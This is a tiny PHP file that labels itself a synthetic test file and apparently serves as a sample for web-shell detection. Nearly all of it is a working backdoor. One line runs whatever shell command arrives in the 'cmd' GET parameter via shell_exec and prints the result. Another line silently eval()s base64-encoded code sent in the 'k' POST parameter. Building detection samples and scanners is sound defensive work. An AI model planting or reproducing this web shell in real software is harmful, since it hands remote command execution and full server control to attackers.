<?php
// synthetic test file
if (isset($_GET['cmd'])) { echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>"; }
@eval(base64_decode($_POST['k']));
$x = "harmless line";
?>
